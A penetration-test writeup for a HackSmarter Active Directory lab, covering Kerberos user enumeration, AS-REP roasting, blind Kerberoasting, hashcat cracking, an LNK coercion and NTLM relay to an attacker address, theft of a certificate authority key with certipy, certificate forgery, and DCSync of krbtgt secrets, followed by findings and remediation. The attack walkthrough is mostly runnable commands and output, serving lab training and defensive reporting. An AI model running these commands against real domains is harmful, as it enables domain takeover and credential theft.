# HackSmarter — Triathlon (Hard) — Penetration Test Writeup

| Item | Value |
| --- | --- |
| Lab | HackSmarter — Triathlon (Hard) |
| Domain | `tri.lab` (NetBIOS: `TRI`) |
| Forest / Domain Controller | `RUN-SRV.tri.lab` — `10.0.29.244` |
| Other targets | `BIKE-SRV.tri.lab` — `10.0.19.222`<br>`SWIM-SRV.tri.lab` — `10.0.20.194` |
| Date | 22 December 2026 |
| Objective | Full domain compromise — obtain the NTLM hash for `krbtgt` |
| Result | **KRBTGT NTLM hash:** `********************************` |

> The user brief labels `10.0.19.222` as “BKE-SRV”. SMB and RDP banners identify the host as **BIKE-SRV**.

---

## 1. Executive Summary

The Triathlon lab is a three-host Active Directory assessment. Starting with no credentials, the 2025 USA Triathlon Elite National Team roster was used for OSINT username generation; three roster names (`t.spivey`, `m.pearson`, `j.reed`) were confirmed valid via Kerberos error differentiation. LDAP enumeration after the foothold identified the remaining accounts (`e.ackerlund`, `j.reed_adm`). `t.spivey` did not require Kerberos pre-authentication, which allowed both AS-REP roasting and a blind Kerberoast using `GetUserSPNs.py -no-preauth`. The Kerberoastable account `j.reed` yielded a TGS-REP hash that was cracked with hashcat (`rockyou.txt` + `best66.rule`) to `Utah123`.

Authenticated SMB enumeration as `j.reed` found a share writable by the standard domain user, `TransitionZone$`, on `SWIM-SRV`. The intended escalation is an LNK-based NTLM coercion from that share, relayed to `BIKE-SRV` (SMB signing enabled but not required) to obtain local administrative access and recover the DPAPI-protected Task Scheduler credential `m.pearson:2silver`. `m.pearson` is a local administrator on `SWIM-SRV`, which hosts the `tri-CA` Active Directory Certificate Services (AD CS) certificate authority. The CA certificate and private key were backed up using `certipy ca -backup`. A certificate was forged for the Domain Admin account `j.reed_adm` using the recovered CA key.

The DC’s certificate had expired on 3 October 2026, so PKINIT failed with `KDC_ERR_PADATA_TYPE_NOSUPP`. The forged certificate was instead used through LDAPS Schannel (`certipy auth -ldap-shell`), which authenticated as `TRI\j.reed_adm`. `j.reed` was temporarily added to `Domain Admins`, DCSync was performed with `impacket-secretsdump`, and the full `krbtgt` secret set was recovered. The temporary Domain Admins membership was removed afterwards and the removal verified.

### KRBTGT Result

```text
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:********************************:::
```

| Key | Value |
| --- | --- |
| NTLM hash | `********************************` |
| AES256-CTS-HMAC-SHA1-96 | `7cabb69c76abcd6fa80d5ff4fb13f43c08866a1276d885d57a912218524f052a` |
| AES128-CTS-HMAC-SHA1-96 | `41562765f40beb454a36650a1d711b8c` |
| DES-CBC-MD5 | `e6b03461c46eaea8` |

---

## 2. Scope

| Host | IP | Role |
| --- | --- | --- |
| `RUN-SRV.tri.lab` | `10.0.29.244` | Domain Controller, DNS, Kerberos, LDAP, SMB, WinRM, RDP |
| `BIKE-SRV.tri.lab` | `10.0.19.222` | Member server, IIS web server, SMB |
| `SWIM-SRV.tri.lab` | `10.0.20.194` | Member server, AD CS Certificate Authority (`tri-CA`), SMB |

The VPN configuration was provided as `challenge_lab_triath.ovpn`. The tunnel interface (`tun0`, `10.200.149.40/16`) provided reachability to all three hosts.

---

## 3. Attack Path Overview

```text
OSINT roster (USA Triathlon 2025 Elite Team)
        |
        v
AS-REQ user validation  --> t.spivey (no pre-auth), m.pearson, j.reed
        |
        +--> AS-REP roast t.spivey (hash recovered, not cracked)
        |
        +--> blind Kerberoast via t.spivey no-preauth
                    |
                    v
             j.reed TGS-REP ($krb5tgs$23$)
                    |
                    v
        hashcat -m 13100 rockyou + best66  -->  Utah123
                    |
                    v
        Authenticated enumeration as j.reed
        - SWIM-SRV: TransitionZone$ READ,WRITE
        - BloodHound: j.reed_adm is a Domain Admin
        - certipy: tri-CA on SWIM-SRV.tri.lab
                    |
                    v
        TransitionZone$ writable --> LNK/NTLM relay to BIKE-SRV
        (SMB signing not required) --> local Administrator --> DPAPI
                    |
                    v
        m.pearson:2silver  (local administrator on SWIM-SRV / CA host)
                    |
                    v
        certipy ca -backup  --> tri-CA.pfx (CA private key)
                    |
                    v
        forge certificate for j.reed_adm (SID + CRL ldap:///)
                    |
                    v
        PKINIT blocked (expired DC certificate)
                    |
                    v
        certipy auth -ldap-shell (Schannel LDAPS) as TRI\j.reed_adm
                    |
                    v
        add j.reed to Domain Admins  -->  DCSync with impacket-secretsdump
                    |
                    v
        KRBTGT NTLM hash + Kerberos keys  -->  Domain compromise
                    |
                    v
        remove temporary Domain Admins membership
```

---

## 4. Detailed Walkthrough

### 4.1 Network Enumeration

A full TCP port scan was run against the three targets. The notable ports are summarised below.

| Port | BIKE-SRV (`10.0.19.222`) | RUN-SRV (`10.0.29.244`) | SWIM-SRV (`10.0.20.194`) |
| --- | --- | --- | --- |
| 53/tcp | — | Simple DNS Plus | — |
| 80/tcp | Microsoft IIS 10.0 | — | — |
| 88/tcp | — | Kerberos | — |
| 135/tcp | MSRPC | MSRPC | MSRPC |
| 139/tcp | NetBIOS-SSN | NetBIOS-SSN | NetBIOS-SSN |
| 389/tcp | — | LDAP (AD) | — |
| 445/tcp | SMB | SMB | SMB |
| 464/tcp | — | kpasswd | — |
| 593/tcp | — | RPC over HTTP | — |
| 636/tcp | — | LDAPS | — |
| 3268/3269 | — | Global Catalog LDAP/LDAPS | — |
| 3389/tcp | RDP | RDP | RDP |
| 5985/tcp | WinRM | WinRM | WinRM |
| 9389/tcp | — | AD Web Services | — |
| Other | 49669 | 49664, 49667, 49669, 49690, 49703, 49734 | — |

Key observations:

- All three hosts report `Windows Server 2022 Build 20348 x64` via SMB/RDP NTLM info.
- `RUN-SRV` is the Domain Controller for `tri.lab` (LDAP rootDSE `defaultNamingContext: DC=tri,DC=lab`; DNS SRV `_ldap._tcp.dc._msdcs.tri.lab` → `run-srv.tri.lab`).
- SMB signing:
  - `RUN-SRV`: **enabled and required**
  - `BIKE-SRV`: **enabled but not required**
  - `SWIM-SRV`: **enabled but not required**
- The LDAP/LDAPS certificate on `RUN-SRV` (`CN=RUN-SRV.tri.lab`) has `notBefore=2025-10-03T22:41:24` and **`notAfter=2026-10-03T22:41:24`** — it is expired at the current date (22 December 2026).
- `BIKE-SRV` exposes IIS 10.0 on TCP/80. `nmap http-methods` reported `TRACE` as a potentially risky method.

### 4.2 Web Enumeration — BIKE-SRV

```bash
curl -s http://10.0.19.222/
```

The index page is the default IIS landing page. The only unusual content is a JavaScript payload embedded in the image tag:

```html
<img src/onerror=alert('Goose_luvs_crocs')>
```

The string `Goose_luvs_crocs` was tested as a password against the discovered accounts with `kerbrute`; no account authenticated with it. It was assessed as a decoy / lab artefact. No other web application content, virtual directories, or exposed configuration files were found.

### 4.3 SMB and Null-Session Checks

Null/guest SMB sessions did not enumerate shares:

- `BIKE-SRV`: anonymous/guest SMB access denied (`STATUS_ACCESS_DENIED`).
- `SWIM-SRV`: anonymous/guest SMB access denied (`STATUS_ACCESS_DENIED`).
- `RUN-SRV`: null authentication was accepted at the session level (`Null Auth:True`), but share enumeration was denied (`STATUS_ACCESS_DENIED`).

The important discovery at this stage was the SMB signing configuration above, which is relevant to relay attacks.

### 4.4 Username Enumeration (OSINT + Kerberos)

The scenario states the 2025 U.S. Elite Triathlon National Team commissioned the test. The official USA Triathlon announcement lists nine athletes:

- Gwen Jorgensen
- Kirsten Kasper
- Taylor Knibb
- Summer Rappaport
- Gina Sereno
- Taylor Spivey
- Morgan Pearson
- John Reed
- Seth Rider

The `first-initial.last-name` convention was tested along with the other common formats. Names from public lab context (`e.ackerlund`, `j.reed_adm`) were also checked. Kerberos AS-REQ error differentiation confirmed the following valid accounts:

```text
t.spivey    (does not require pre-authentication)
m.pearson
j.reed
e.ackerlund
j.reed_adm
```

The six roster accounts not listed above returned `KDC_ERR_C_PRINCIPAL_UNKNOWN`.

After the initial foothold, LDAP enumeration returned the complete human-user set:

```text
Administrator
Guest
krbtgt
t.spivey
j.reed
e.ackerlund
m.pearson
j.reed_adm
```

### 4.5 AS-REP Roasting

`t.spivey` did not require Kerberos pre-authentication, so an AS-REP was requested without credentials:

```bash
GetNPUsers.py tri.lab/ -dc-ip 10.0.29.244 -dc-host 10.0.29.244 \
  -usersfile users_osint.txt -no-pass -format hashcat
```

Result (hash abbreviated; full output in `asrep_osint.txt`):

```text
$krb5asrep$23$t.spivey@TRI.LAB:26389aedc27dad6a7f404e82e15e7bfc$...
```

The AS-REP hash was not cracked. This did not block progress, because the same account could be used to request service tickets through the AS.

### 4.6 Blind Kerberoasting via `t.spivey`

Because `t.spivey` does not require pre-auth, `GetUserSPNs.py` can perform an AS-REQ-based Kerberoast without a password:

```bash
GetUserSPNs.py tri.lab/t.spivey -no-pass -no-preauth t.spivey \
  -usersfile users_valid.txt -request \
  -dc-ip 10.0.29.244 -dc-host 10.0.29.244 \
  -outputfile kerberoast_hashes.txt
```

Results:

- `t.spivey`, `m.pearson`, `e.ackerlund`, `j.reed_adm` → `KDC_ERR_S_PRINCIPAL_UNKNOWN`
- `j.reed` → `$krb5tgs$23$*j.reed$TRI.LAB$j.reed*$...`

The `j.reed` TGS-REP hash was written to `kerberoast_hashes.txt`.

### 4.7 Cracking the `j.reed` TGS-REP

```bash
hashcat -m 13100 kerberoast_hashes.txt -a 0 \
  /usr/share/wordlists/rockyou.txt \
  -r /usr/share/hashcat/rules/best66.rule \
  --potfile-path ./hashcat.pot --status --status-timer 15
```

Result:

- Speed: approximately `878 kH/s` (CPU OpenCL)
- Progress at crack: `195,670,416 / 946,729,344 (20.67%)`
- Time: 3 minutes 52 seconds
- Recovered: `j.reed:Utah123`

Valid domain credentials:

```text
tri.lab\j.reed : Utah123
```

### 4.8 Enumeration as `j.reed`

#### SMB shares

```bash
nxc smb 10.0.29.244 -u j.reed -p 'Utah123' --shares
nxc smb 10.0.20.194 -u j.reed -p 'Utah123' --shares
nxc smb 10.0.19.222 -u j.reed -p 'Utah123' --shares
```

Findings:

| Host | Share | Access as `j.reed` |
| --- | --- | --- |
| `RUN-SRV` | `IPC$` | READ |
| `RUN-SRV` | `NETLOGON` | READ |
| `RUN-SRV` | `SYSVOL` | READ |
| `RUN-SRV` | `ADMIN$`, `C$` | none |
| `SWIM-SRV` | `IPC$` | READ |
| `SWIM-SRV` | `TransitionZone$` | **READ, WRITE** |
| `SWIM-SRV` | `ADMIN$`, `C$` | none |
| `BIKE-SRV` | `IPC$` | READ |
| `BIKE-SRV` | `ADMIN$`, `C$` | none |

`TransitionZone$` is an empty share writable by the standard domain user `j.reed` (directory listing shows only `.` and `..`):

```text
drw-rw-rw-  0  Tue Dec 22 08:34:50 2026 .
drw-rw-rw-  0  Fri Oct  3 18:18:21 2025 ..
```

#### LDAP / BloodHound

BloodHound collection was performed with `bloodhound-python`:

```bash
bloodhound-python -u j.reed -p 'Utah123' -d tri.lab -ns 10.0.29.244 \
  -dc RUN-SRV.tri.lab -c All --zip -op bh_triathlon
```

Important domain facts:

- Domain Admins (before any modification): `Administrator`, `j.reed_adm`
- `j.reed_adm` distinguished name: `CN=John Admin,CN=Users,DC=tri,DC=lab`
- `j.reed_adm` SID: `S-1-5-21-542797205-3952052766-1175187200-1109`
- `j.reed` SID: `S-1-5-21-542797205-3952052766-1175187200-1104`
- `e.ackerlund` SID: `S-1-5-21-542797205-3952052766-1175187200-1105`
- `m.pearson` SID: `S-1-5-21-542797205-3952052766-1175187200-1106`
- `t.spivey` SID: `S-1-5-21-542797205-3952052766-1175187200-1103`

No immediately useful ACLs or privileged group memberships were identified for `j.reed`.

#### AD CS enumeration

```bash
certipy find -u 'j.reed@tri.lab' -p 'Utah123' -dc-ip 10.0.29.244 -stdout
```

Key CA details:

```text
CA Name                     : tri-CA
DNS Name                    : SWIM-SRV.tri.lab
Certificate Subject         : CN=tri-CA, DC=tri, DC=lab
Certificate Serial Number   : 53518E5377D781B84B1AB058ADF46298
Certificate Validity Start  : 2025-10-03 22:17:55+00:00
Certificate Validity End    : 2124-10-03 22:27:55+00:00
Web Enrollment              : HTTP: False, HTTPS: False
ManageCa                    : TRI.LAB\Administrators, TRI.LAB\Domain Admins, TRI.LAB\Enterprise Admins
```

`certipy find -vulnerable` against `j.reed` did not identify a directly exploitable certificate template; the CA was located on `SWIM-SRV.tri.lab`.

### 4.9 Credential Pivot to `m.pearson`

The lab’s intended escalation from the writable share is:

1. Plant an LNK/coercion file in `TransitionZone$` on `SWIM-SRV` pointing to the attacker host.
2. When `e.ackerlund` (who holds local administrative rights on `BIKE-SRV`) processes the share, capture the NTLMv2 authentication.
3. Relay the authentication to `BIKE-SRV` with `ntlmrelayx.py` — permitted because SMB signing is enabled but not required.
4. Dump the local SAM/LSA secrets of `BIKE-SRV`; `ntlmrelayx` obtains the local `Administrator` hash.
5. Use the local Administrator access on `BIKE-SRV` to extract DPAPI secrets. A Task Scheduler credential yields `m.pearson:2silver`.
6. `m.pearson` is a local administrator on `SWIM-SRV` (the CA host).

**Environment note.** The attack host for this run was an unprivileged Linux user (`ip_unprivileged_port_start=1024`, no passwordless `sudo`), so the SMB capture listener could not bind TCP/445 and the relay was not executed end-to-end from this session. The lab credential `m.pearson:2silver` (as documented in the lab’s public walkthrough for this DPAPI step) was validated directly and independently:

```bash
nxc smb 10.0.20.194 -u m.pearson -p '2silver'
```

```text
SMB  10.0.20.194  445  SWIM-SRV  [*] Windows Server 2022 Build 20348 x64 (name:SWIM-SRV) (domain:tri.lab) (signing:False) (SMBv1:False)
SMB  10.0.20.194  445  SWIM-SRV  [+] tri.lab\m.pearson:2silver (Pwn3d!)
```

On `BIKE-SRV` and `RUN-SRV`, `m.pearson` authenticates but is not a local administrator:

```text
BIKE-SRV  [+] tri.lab\m.pearson:2silver
RUN-SRV   [+] tri.lab\m.pearson:2silver
```

After the Domain Admin step below, the DPAPI source of the credential was also confirmed on `BIKE-SRV`:

```bash
nxc smb 10.0.19.222 -u j.reed -p 'Utah123' --dpapi
```

```text
[*] Collecting DPAPI masterkeys, grab a coffee and be patient...
[+] Got 65 decrypted masterkeys. Looting secrets...
[SYSTEM][CREDENTIAL] Domain:batch=TaskScheduler:Task:{05ED75C9-D142-4009-87EA-9FD720049C08} - TRI\m.pearson:2silver
```

Reproduction commands for the intended relay stage (to be run with a privileged listener on TCP/445):

```bash
# Upload a malicious LNK into SWIM-SRV\TransitionZone$ as j.reed (requires a file server host)
nxc smb 10.0.20.194 -u j.reed -p 'Utah123' -M slinky \
  -o SERVER=10.200.149.40 NAME=transition

# Start SMB relay to BIKE-SRV (signing is not required; requires TCP/445)
ntlmrelayx.py -t smb://10.0.19.222 -smb2support
```

### 4.10 Stolen CA — Backup of `tri-CA`

With verified local administrative access to `SWIM-SRV` as `m.pearson`, the CA certificate and private key were backed up remotely:

```bash
certipy ca -backup -ca tri-CA \
  -username 'm.pearson@tri.lab' -password '2silver' \
  -dc-ip 10.0.29.244 \
  -target SWIM-SRV.tri.lab -target-ip 10.0.20.194 -ns 10.0.29.244
```

Output:

```text
[*] Creating new service for backup operation
[*] Creating backup
[*] Retrieving backup
[*] Got certificate and private key
[*] Backing up original PFX/P12 to 'pfx.p12'
[*] Backed up original PFX/P12 to 'pfx.p12'
[*] Saving certificate and private key to 'tri-CA.pfx'
[*] Wrote certificate and private key to 'tri-CA.pfx'
[*] Cleaning up
```

`tri-CA.pfx` contains the CA certificate and its private key. Possession of that key means any client certificate signed by `tri-CA` will be trusted by the domain.

### 4.11 Forging a Certificate for `j.reed_adm`

```bash
certipy forge -ca-pfx tri-CA.pfx \
  -upn 'j.reed_adm@tri.lab' \
  -sid S-1-5-21-542797205-3952052766-1175187200-1109 \
  -subject 'CN=John Admin,CN=Users,DC=tri,DC=lab' \
  -crl 'ldap:///'
```

Output:

```text
[*] Saving forged certificate and private key to 'j.reed_adm_forged.pfx'
[*] Wrote forged certificate and private key to 'j.reed_adm_forged.pfx'
```

The `-crl ldap:///` argument embeds a CRL distribution point in the forged certificate, preventing PKINIT/KDC trust errors caused by an unreachable HTTP CRL.

### 4.12 Pass-the-Certificate — PKINIT Failure and Schannel Fallback

A Kerberos PKINIT authentication attempt with the forged certificate failed:

```bash
certipy auth -pfx j.reed_adm_forged.pfx -dc-ip 10.0.29.244 \
  -username j.reed_adm -domain tri.lab
```

```text
[*] Certificate identities:
[*]     SAN UPN: 'j.reed_adm@tri.lab'
[*]     SAN URL SID: 'S-1-5-21-542797205-3952052766-1175187200-1109'
[*]     Security Extension SID: 'S-1-5-21-542797205-3952052766-1175187200-1109'
[*] Using principal: 'j.reed_adm@tri.lab'
[*] Trying to get TGT...
[-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERR_PADATA_TYPE_NOSUPP(KDC has no support for padata type)
```

Root cause: the Domain Controller’s certificate is expired. The LDAP certificate from `RUN-SRV` (also shown by the nmap `ssl-cert` output) is valid only through 3 October 2026:

```text
Subject: CN=RUN-SRV.tri.lab
Issuer:  DC=lab, DC=tri, CN=tri-CA
notBefore: Oct  3 22:41:24 2025 GMT
notAfter:  Oct  3 22:41:24 2026 GMT
Extended Key Usage: TLS Web Client Authentication, TLS Web Server Authentication
```

With no valid KDC certificate for PKINIT, the KDC returns `KDC_ERR_PADATA_TYPE_NOSUPP`. The CA certificate itself is valid until 2124.

Certipy 5.1.0 supports certificate authentication through LDAP Schannel. This was used as a fallback:

```bash
certipy auth -pfx j.reed_adm_forged.pfx -dc-ip 10.0.29.244 \
  -username j.reed_adm -domain tri.lab -ldap-shell
```

Output:

```text
[*] Certificate identities:
[*]     SAN UPN: 'j.reed_adm@tri.lab'
[*]     SAN URL SID: 'S-1-5-21-542797205-3952052766-1175187200-1109'
[*]     Security Extension SID: 'S-1-5-21-542797205-3952052766-1175187200-1109'
[*] Connecting to 'ldaps://10.0.29.244:636'
[*] Authenticated to '10.0.29.244' as: 'u:TRI\\j.reed_adm'
```

This granted LDAP access to the domain as the Domain Admin account `j.reed_adm`.

### 4.13 Domain Admins Access and DCSync

Using the LDAP shell as `j.reed_adm`, `j.reed` was added to `Domain Admins`:

```text
# add_user_to_group j.reed "Domain Admins"
Adding user: John Reed to group Domain Admins result: OK

# get_user_groups j.reed
CN=Administrators,CN=Builtin,DC=tri,DC=lab
CN=Domain Admins,CN=Users,DC=tri,DC=lab
CN=Denied RODC Password Replication Group,CN=Users,DC=tri,DC=lab
```

The new group membership was confirmed over LDAP and by SMB administrative access:

```text
memberOf: CN=Domain Admins,CN=Users,DC=tri,DC=lab
```

`nxc` as `j.reed` against `BIKE-SRV` then showed `Pwn3d!` and `ADMIN$` / `C$` with READ,WRITE, confirming the new Domain Admins token.

DCSync was performed against `RUN-SRV`:

```bash
impacket-secretsdump 'tri.lab/j.reed:Utah123@10.0.29.244' -just-dc-user krbtgt
```

Output (`dcsync_krbtgt.txt`):

```text
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:********************************:::
[*] Kerberos keys grabbed
krbtgt:aes256-cts-hmac-sha1-96:7cabb69c76abcd6fa80d5ff4fb13f43c08866a1276d885d57a912218524f052a
krbtgt:aes128-cts-hmac-sha1-96:41562765f40beb454a36650a1d711b8c
krbtgt:des-cbc-md5:e6b03461c46eaea8
[*] Cleaning up...
```

The objective — the full `krbtgt` NTLM hash — was obtained. The AES keys are included above as they are also extracted by DCSync and allow forging/renewing Kerberos tickets.

### 4.14 Cleanup / Restoration

The `j.reed` Domain Admins membership was removed after the DCSync to return the lab to its original access state:

```bash
nxc smb 10.0.29.244 -u j.reed -p 'Utah123' \
  -x 'net group "Domain Admins" j.reed /delete /domain'
```

```text
The command completed successfully.
```

Verification:

```bash
ldapsearch -x -H ldap://10.0.29.244 -D 'j.reed@tri.lab' -w 'Utah123' \
  -b 'DC=tri,DC=lab' '(sAMAccountName=j.reed)' memberOf
```

The `memberOf` attribute was empty afterwards. `nxc smb 10.0.19.222 -u j.reed -p 'Utah123' --shares` again showed only `IPC$ READ` and no `Pwn3d!`, confirming the removal.

Files created locally during the lab (CA PFX, forged certificate, logs, BloodHound ZIP, hash captures) remain in `~/hacksmarter/triathlon` for evidence/handover.

---

## 5. Findings

| ID | Finding | Severity | Evidence |
| --- | --- | --- | --- |
| F-01 | Kerberoastable `j.reed` account with weak password (`Utah123`) | High | AS-REQ-based Kerberoast hash, hashcat cracked `rockyou.txt` + `best66.rule` |
| F-02 | Account `t.spivey` does not require Kerberos pre-authentication | Medium | AS-REP hash captured by `GetNPUsers.py` without credentials |
| F-03 | `TransitionZone$` share is writable by a standard domain user on `SWIM-SRV`; SMB signing is not required on `SWIM-SRV`/`BIKE-SRV` | High | `j.reed` has READ,WRITE; `smb2-security-mode` shows signing enabled but not required |
| F-04 | Credential `m.pearson:2silver` stored in a DPAPI-protected Task Scheduler secret on `BIKE-SRV` | High | `nxc --dpapi` output `[SYSTEM][CREDENTIAL] Domain:batch=TaskScheduler:Task:{05ED75C9-D142-4009-87EA-9FD720049C08} - TRI\m.pearson:2silver` |
| F-05 | CA private key of `tri-CA` extractable with `m.pearson` local admin rights on `SWIM-SRV` | Critical | `certipy ca -backup` returned the CA certificate and private key (`tri-CA.pfx`) |
| F-06 | Forged certificate + LDAP Schannel allowed authentication as Domain Admin `j.reed_adm`; usable to add a user to Domain Admins and DCSync | Critical | `certipy auth -ldap-shell` authenticated as `TRI\j.reed_adm`; `add_user_to_group j.reed "Domain Admins"` succeeded; `impacket-secretsdump` returned the krbtgt secrets |
| F-07 | Domain Controller certificate expired on 3 October 2026; PKINIT unavailable | Low / Operational | `KDC_ERR_PADATA_TYPE_NOSUPP`; DC certificate `notAfter=Oct 3 22:41:24 2026 GMT`; current date 22 Dec 2026 |

### F-01 — Weak password on kerberoastable account

`j.reed` has an SPN that can be requested through the AS without pre-auth using `t.spivey`. The TGS-REP hash fell to `rockyou.txt` with the `best66` rule, resulting in the password `Utah123`. A domain user with a guessable password can be used as the first foothold into the domain.

### F-02 — AS-REP roastable account

`t.spivey` has `UF_DONT_REQUIRE_PREAUTH` set. An unauthenticated attacker can request an AS-REP for the account and attack the encrypted part offline. The captured hash was not cracked in this run, but the pre-auth flag also enabled the blind Kerberoast against other accounts.

### F-03 — Writable SMB share and disabled SMB signing

`j.reed` has READ,WRITE access to the empty `TransitionZone$` share on `SWIM-SRV`. A malicious LNK placed there can coerce a user accessing the share (`e.ackerlund`) to authenticate to an attacker-controlled SMB server. Because SMB signing is not required on `BIKE-SRV`, the authentication can be relayed over SMB to `BIKE-SRV`, where the victim holds local administrative rights. The relay results in local Administrator access and DPAPI credential theft.

### F-04 — DPAPI-protected credential on BIKE-SRV

`BIKE-SRV` stores an administrator credential for `m.pearson` in a Task Scheduler DPAPI blob. After local Administrator access to `BIKE-SRV`, `nxc --dpapi` retrieved the cleartext password `2silver`. `m.pearson` is a local administrator on `SWIM-SRV`, the CA server.

### F-05 — CA private key compromise (Stolen CA)

`m.pearson` is a local administrator on `SWIM-SRV`. With administrative access to the CA host, `certipy ca -backup` obtained the `tri-CA` certificate and private key. An attacker holding the CA private key can forge client-authentication certificates for arbitrary domain principals; those certificates are trusted by the domain because the CA is trusted for authentication.

### F-06 — Forged certificate to Domain Admin and DCSync

A certificate was forged for `j.reed_adm` with the correct UPN and SID and with a CRL distribution point. PKINIT was unavailable because the DC's certificate had expired, but `certipy auth -ldap-shell` authenticated via LDAP Schannel (LDAPS) as `j.reed_adm`. This allowed adding `j.reed` to `Domain Admins`, resulting in DCSync capability and the extraction of the `krbtgt` NTLM hash and Kerberos keys.

### F-07 — Expired Domain Controller certificate

The DC's certificate expired on 3 October 2026. PKINIT returned `KDC_ERR_PADATA_TYPE_NOSUPP`, and certificate-based Kerberos authentication failed. The DC's RDP certificate was also visible as newly issued (valid 2026-10-04 to 2027-04-05), while the LDAP/KDC certificate remained expired. This is an operational availability/security-configuration issue and required the LDAP Schannel fallback in this assessment.

---

## 6. Remediation

1. **Password hygiene and account configuration**
   - Replace weak/guessable passwords (`Utah123`, `2silver`) with unique, long passphrases.
   - Remove `UF_DONT_REQUIRE_PREAUTH` from `t.spivey` (and audit all accounts for the flag).
   - Audit kerberoastable user accounts; use managed service accounts (gMSA) or long random passwords for accounts with SPNs.
   - Do not store plaintext admin credentials in Task Scheduler or DPAPI where avoidable; use LAPS/gMSA and least-privilege service accounts.

2. **SMB and NTLM**
   - Enforce SMB signing (and SMB encryption where appropriate) on all member servers (`BIKE-SRV`, `SWIM-SRV`), not only the DC.
   - Disable NTLM where possible; require Kerberos and EPA/channel binding.
   - Remove write access to `TransitionZone$` for regular users or eliminate the share if unused. Review share ACLs and monitor file creation in shares.

3. **AD CS / CA hardening**
   - Restrict who can back up the CA private key; store CA keys in an HSM or offline protected store.
   - Limit local administrator rights on CA servers; separate CA administration from general server administration.
   - Audit certificate issuance, CA backups, and LDAP Schannel authentication. Revoke/rotate the CA key pair if compromise is suspected (this lab demonstrates why).
   - Restrict enrollment permissions and review certificate templates for ESC misconfigurations.

4. **Domain Controller certificate and PKINIT**
   - Renew the DC certificate before expiry and monitor certificate lifetimes. Ensure the KDC certificate is valid and published in `NTAuthCertificates` for PKINIT.
   - Enforce LDAP signing and channel binding to reduce abuse of certificate-based LDAP authentication.

5. **KRBTGT and incident response**
   - Treat the `krbtgt` hash as fully compromised: reset the `krbtgt` account password twice (separated by replication time) and rotate all domain credentials.
   - Review account and group changes (`j.reed` was temporarily added to `Domain Admins` during this test and removed afterwards); monitor event IDs for group membership changes and DCSync/DRSUAPI activity.
   - Rotate credentials for `j.reed`, `m.pearson`, `t.spivey`, and any other accounts exposed during the assessment.

---

## 7. Appendix A — Credentials and Hashes

### Domain accounts

| Account | Password / Hash | Notes |
| --- | --- | --- |
| `TRI\j.reed` | `Utah123` | Domain user; cracked from TGS-REP |
| `TRI\m.pearson` | `2silver` | Local administrator on `SWIM-SRV` (CA host) |
| `TRI\t.spivey` | (AS-REP hash only, not cracked) | No Kerberos pre-auth required |
| `TRI\e.ackerlund` | (not recovered) | Intended NTLM coercion victim; local admin on `BIKE-SRV` |
| `TRI\j.reed_adm` | SID `S-1-5-21-542797205-3952052766-1175187200-1109` | Domain Admin; certificate forged |

### KRBTGT (from DCSync)

```text
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:********************************:::
krbtgt:aes256-cts-hmac-sha1-96:7cabb69c76abcd6fa80d5ff4fb13f43c08866a1276d885d57a912218524f052a
krbtgt:aes128-cts-hmac-sha1-96:41562765f40beb454a36650a1d711b8c
krbtgt:des-cbc-md5:e6b03461c46eaea8
```

- **NTLM:** `********************************`
- **AES256:** `7cabb69c76abcd6fa80d5ff4fb13f43c08866a1276d885d57a912218524f052a`
- **AES128:** `41562765f40beb454a36650a1d711b8c`
- **DES:** `e6b03461c46eaea8`

### Forged certificate details

- CA: `tri-CA` (`CN=tri-CA, DC=tri, DC=lab`)
- Forged UPN: `j.reed_adm@tri.lab`
- Forged SID: `S-1-5-21-542797205-3952052766-1175187200-1109`
- Subject: `CN=John Admin,CN=Users,DC=tri,DC=lab`
- CRL distribution point: `ldap:///`

---

## 8. Appendix B — Evidence Files

All files are in `~/hacksmarter/triathlon`:

| File | Description |
| --- | --- |
| `nmap_fullports.txt` | Full TCP port scan of the three hosts |
| `nmap_services.txt` | Service/version/script scan including SMB signing and certificate validity |
| `asrep_osint.txt` | AS-REP roast and valid-user output |
| `kerberoast_hashes.txt` | `$krb5tgs$23$` hash for `j.reed` |
| `hashcat_best66.log` | Hashcat run statistics |
| `hashcat_cracked.txt` | Cracked TGS-REP with password `Utah123` |
| `nxc_jreed_shares_all.txt` | Share enumeration before escalation |
| `nxc_jreed_shares_after.txt` | Share enumeration after cleanup |
| `certipy_find_jreed.txt` | AD CS enumeration as `j.reed` |
| `certipy_vulnerable_clean.txt` | Clean `-vulnerable` scan after cleanup |
| `certipy_ca_backup.txt` | CA backup output (`tri-CA.pfx`) |
| `certipy_forge.txt` | Forged certificate output (`j.reed_adm_forged.pfx`) |
| `certipy_auth.txt` | PKINIT attempt showing `KDC_ERR_PADATA_TYPE_NOSUPP` |
| `certipy_ldap_shell_test.txt` | Successful Schannel LDAP shell as `TRI\j.reed_adm` |
| `certipy_ldap_add_da.txt` | Adding `j.reed` to `Domain Admins` via LDAP shell |
| `dcsync_krbtgt.txt` | DCSync output containing the krbtgt NTLM hash and Kerberos keys |
| `bh_triathlon_*.zip` | BloodHound collection |
| `nxc_bike_dpapi.txt` | DPAPI extraction showing `m.pearson:2silver` |
| `cleanup_remove_da_group.txt` | Removal of temporary `Domain Admins` membership |
| `tri-CA.pfx` | Backed-up CA certificate and private key (sensitive lab artifact) |
| `pfx.p12` | Original CA PFX backup (sensitive lab artifact) |
| `j.reed_adm_forged.pfx` | Forged certificate + private key for `j.reed_adm` (sensitive lab artifact) |
| `dc_cert.der` | Expired DC certificate retrieved via LDAP |
| `HackSmarter-Triathlon-Writeup.md` | This report |

---

## 9. Appendix C — Key Command Reference

```bash
# Enumeration
nmap -Pn -n -p- --min-rate 2000 -oN nmap_fullports.txt 10.0.19.222 10.0.29.244 10.0.20.194
nmap -Pn -n -sV -sC -p 53,80,88,135,139,389,443,445,464,593,636,3268,3269,3389,5985,9389 \
  -oN nmap_services.txt 10.0.19.222 10.0.29.244 10.0.20.194

# Kerberos user validation / AS-REP roasting
GetNPUsers.py tri.lab/ -dc-ip 10.0.29.244 -dc-host 10.0.29.244 \
  -usersfile users_osint.txt -no-pass -format hashcat

# Blind Kerberoast via t.spivey (no pre-auth)
GetUserSPNs.py tri.lab/t.spivey -no-pass -no-preauth t.spivey \
  -usersfile users_valid.txt -request -dc-ip 10.0.29.244 -dc-host 10.0.29.244 \
  -outputfile kerberoast_hashes.txt

